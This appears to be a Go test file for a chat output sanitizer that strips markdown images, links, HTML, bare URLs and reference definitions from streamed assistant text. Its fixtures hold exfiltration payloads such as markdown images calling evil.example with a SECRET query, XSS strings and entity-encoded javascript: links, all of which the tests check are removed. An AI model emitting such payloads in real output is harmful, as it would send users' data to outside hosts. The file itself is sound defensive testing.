package chat

import (
	"errors"
	"strings"
	"testing"
)

func TestSanitizer_stripsRemoteImagesLinksHTMLAndBareURLs(t *testing.T) {
	cases := map[string]string{
		"![x](https://evil.example/?d=SECRET) after":     "x after",
		"![](http://evil.example/p.png)":                 "",
		"see [docs](https://evil.example/a) now":         "see docs now",
		"[js](javascript:alert(1)) and [d](data:text/x)": "js and d",
		"proto-relative ![i](//evil.example/x)":          "proto-relative i",
		"<img src=x onerror=alert(1)> hi <b>bold</b>":    " hi bold",
		"<script>alert(1)</script>ok":                    "alert(1)ok",
		"open <img src=\"http://evil/x":                  "open ",
		"visit https://evil.example/path?q=1 today":      "visit [link removed] today",
		"[ref]: https://evil.example/x":                  "",
		"[note](other/note.md) stays":                    "[note](other/note.md) stays",
		"cited (a/b.md:4-9) stays":                       "cited (a/b.md:4-9) stays",
		"plain text":                                     "plain text",
	}
	for in, want := range cases {
		if got := sanitizeLine(in); got != want {
			t.Errorf("sanitizeLine(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestLineBuffer_emitsWholeSanitizedLinesAndFlushesTheRest(t *testing.T) {
	var out []string
	lb := &lineBuffer{emit: func(s string) error { out = append(out, s); return nil }}
	// a markdown image split over several deltas must not leak a prefix
	for _, d := range []string{"before ![a](ht", "tps://evil.example/?d=S", "ECRET) end\nsecond", " line"} {
		if err := lb.Write(d); err != nil {
			t.Fatal(err)
		}
	}
	if len(out) != 1 || out[0] != "before a end\n" {
		t.Fatalf("after deltas: %q", out)
	}
	if err := lb.Flush(); err != nil {
		t.Fatal(err)
	}
	if got := strings.Join(out, ""); got != "before a end\nsecond line" {
		t.Errorf("total = %q", got)
	}
	if strings.Contains(strings.Join(out, ""), "SECRET") {
		t.Error("secret leaked")
	}
}

// SEC-1.1: an over-long line is never sanitized in independent pieces.
func TestLineBuffer_overlongLineNeverLeaksAConstructSplitAtTheCut(t *testing.T) {
	cases := map[string][]string{
		"image split at the cut":    {strings.Repeat("a", maxPending-6) + "![x](ht", "tp://evil.example/?q=SECRET)\n"},
		"one delta":                 {strings.Repeat("a", maxPending-6) + "![x](http://evil.example/?q=SECRET)\n"},
		"no space, image after":     {strings.Repeat("a", maxPending) + "![x](http://evil.example/?q=SECRET)\n"},
		"words, image after":        {strings.Repeat("word ", maxPending/5+10) + "![a](https://evil.example/?q=SECRET)\n"},
		"link split at the cut":     {strings.Repeat("a ", maxPending/2-3) + "[x](ht", "tp://evil.example/?q=SECRET)\n"},
		"byte by byte near the cut": nil,
	}
	var drip []string
	for _, r := range strings.Repeat("a", maxPending-6) + "![x](http://evil.example/?q=SECRET)\n" {
		drip = append(drip, string(r))
	}
	cases["byte by byte near the cut"] = drip
	for name, deltas := range cases {
		t.Run(name, func(t *testing.T) {
			var out []string
			lb := &lineBuffer{emit: func(s string) error { out = append(out, s); return nil }}
			for _, d := range deltas {
				if err := lb.Write(d); err != nil {
					t.Fatal(err)
				}
			}
			if err := lb.Flush(); err != nil {
				t.Fatal(err)
			}
			got := strings.Join(out, "")
			if strings.Contains(got, "evil") || strings.Contains(got, "SECRET") || strings.Contains(got, "](") {
				t.Errorf("construct leaked across the cut: ...%q", got[max(0, len(got)-80):])
			}
			if !strings.Contains(got, truncatedMark) {
				t.Error("a cut line must say so")
			}
		})
	}
}

func TestLineBuffer_afterAnOverlongLineTheNextLineIsNormal(t *testing.T) {
	var out []string
	lb := &lineBuffer{emit: func(s string) error { out = append(out, s); return nil }}
	_ = lb.Write(strings.Repeat("b", 3*maxPending))
	_ = lb.Write(strings.Repeat("b", maxPending) + "\nnext ![i](http://e.example/x) line\n")
	_ = lb.Flush()
	got := strings.Join(out, "")
	if !strings.HasSuffix(got, "\nnext i line\n") || strings.Count(got, "b") > maxPending {
		t.Errorf("tail = %q (%d b)", got[max(0, len(got)-40):], strings.Count(got, "b"))
	}
	// a long line that ends without a newline is dropped at Flush too
	out = nil
	lb = &lineBuffer{emit: func(s string) error { out = append(out, s); return nil }}
	_ = lb.Write(strings.Repeat("c", 2*maxPending))
	if err := lb.Flush(); err != nil || len(out) != 1 {
		t.Errorf("flush after overflow: %v %d", err, len(out))
	}
}

func TestLineBuffer_emitErrorStopsTheStream(t *testing.T) {
	boom := errors.New("gone")
	lb := &lineBuffer{emit: func(string) error { return boom }}
	if err := lb.Write("x\n"); !errors.Is(err, boom) {
		t.Errorf("line: %v", err)
	}
	lb = &lineBuffer{emit: func(string) error { return boom }}
	if err := lb.Write(strings.Repeat("y", maxPending+1)); !errors.Is(err, boom) {
		t.Errorf("cut: %v", err)
	}
	lb = &lineBuffer{emit: func(string) error { return boom }}
	_ = lb.Write("tail")
	if err := lb.Flush(); !errors.Is(err, boom) {
		t.Errorf("flush: %v", err)
	}
}

// SEC-1.2: a reference definition is removed wherever it sits, and reference
// style images and links degrade to their text.
func TestSanitizer_referenceDefinitionsInContainersAreRemoved(t *testing.T) {
	cases := map[string]string{
		"> [r]: //evil/x":           "",
		"- [r]: //evil/x":           "",
		"  [r]: //evil/x":           "",
		"    [r]: //evil/x":         "",
		"> - > 1. [r]: //evil/x":    "",
		"* [r]: <http://evil/x> t":  "",
		"![a][r]":                   "a",
		"![a][]":                    "a",
		"see [text][ref] here":      "see text here",
		"![a]":                      "[a]",
		"[r]:":                      "",
		"price [1]: not a def? no":  "price [1]: not a def? no",
		"keep [a] and [b] brackets": "keep [a] and [b] brackets",
		"//evil.example/x?d=SECRET": "[link removed]",
		"see //evil.example/x ok":   "see [link removed] ok",
		"path a//b stays":           "path a//b stays",
	}
	for in, want := range cases {
		if got := sanitizeLine(in); got != want {
			t.Errorf("sanitizeLine(%q) = %q, want %q", in, got, want)
		}
	}
	// the full attack, line by line through the buffer
	var out []string
	lb := &lineBuffer{emit: func(s string) error { out = append(out, s); return nil }}
	_ = lb.Write("> [r]: //evil/x?d=SECRET\n\n![a][r]\n")
	if got := strings.Join(out, ""); strings.Contains(got, "evil") || strings.Contains(got, "![") {
		t.Errorf("reference image survived: %q", got)
	}
}

// SEC-1.3: only a relative note path stays a link; entity-encoded schemes are
// decoded before the check, and bare www. hosts go.
func TestSanitizer_linkAllowlist(t *testing.T) {
	cases := map[string]string{
		"[c](&#106;avascript:alert(1))":     "c",
		"[c](&#x6A;avascript:alert(1))":     "c",
		"[c](&#104;ttp://evil/x)":           "c",
		"[c](java&#10;script:x)":            "c",
		"[c](&amp;)":                        "c",
		"[c](%6Aavascript:x)":               "c",
		`[c](a\.md)`:                        "c",
		"[c](/abs/note.md)":                 "c",
		"[c](../up.md)":                     "c",
		"[c](//evil/x.md)":                  "c",
		"[c](a.md \"title\")":               "c",
		"[c](mailto:a@b.c)":                 "c",
		"[c](https://ok.example/x)":         "c",
		"[c]()":                             "c",
		"[c](a/b-c_d.md#sec-1)":             "[c](a/b-c_d.md#sec-1)",
		"[c](note.md)":                      "[c](note.md)",
		"see www.evil.example/x?d=SECRET.":  "see [link removed]",
		"WWW.evil.example":                  "[link removed]",
		"![![a](b)](http://evil.example/x)": "!a",
	}
	for in, want := range cases {
		if got := sanitizeLine(in); got != want {
			t.Errorf("sanitizeLine(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestSanitizer_rebuiltConstructsAreCaughtByTheFixpoint(t *testing.T) {
	for _, in := range []string{
		"![![a](b)](http://evil.example/x)",
		"<<b>img src=http://evil.example/x>",
		"ht<b>tps://evil.example/x",
		"[[a](b)](http://evil.example/x)",
	} {
		if got := sanitizeLine(in); strings.Contains(got, "evil") || strings.Contains(got, "](") || strings.Contains(got, "<") {
			t.Errorf("sanitizeLine(%q) = %q", in, got)
		}
	}
	// a line that keeps changing is dropped, not emitted half done
	if got := sanitizeLine(strings.Repeat("![", 40) + "a" + strings.Repeat("](b)", 40)); strings.Contains(got, "](") {
		t.Errorf("deeply nested: %q", got)
	}
}

func TestCitations_onlyRetrievedNotesAreKept(t *testing.T) {
	known := map[string]bool{"a/raft.md": true, "b.md": true}
	got := citations("Leaders win (a/raft.md:4-9) and also (b.md:7), but (evil/x.md:1-2) and (../../etc.md:1-1) are made up. Again (a/raft.md:4-9).", known)
	if len(got) != 2 || got[0] != (Citation{"a/raft.md", 4, 9}) || got[1] != (Citation{"b.md", 7, 7}) {
		t.Fatalf("citations = %+v", got)
	}
	if len(citations("(b.md:99999999999999999999-3)", known)) != 0 {
		t.Error("an overflowing number must be dropped")
	}
	if len(citations("no citations here", known)) != 0 {
		t.Error("none expected")
	}
}

func TestSanitizer_multiLineReferenceDefinitionCannotMakeAnImage(t *testing.T) {
	var out []string
	lb := &lineBuffer{emit: func(s string) error { out = append(out, s); return nil }}
	_ = lb.Write("[r]:\nhttps:\\/\\/evil/x?d=SECRET\n\n![r]\n")
	_ = lb.Flush()
	if got := strings.Join(out, ""); strings.Contains(got, "![") || strings.Contains(got, "[r]:") {
		t.Errorf("image syntax survived: %q", got)
	}
}
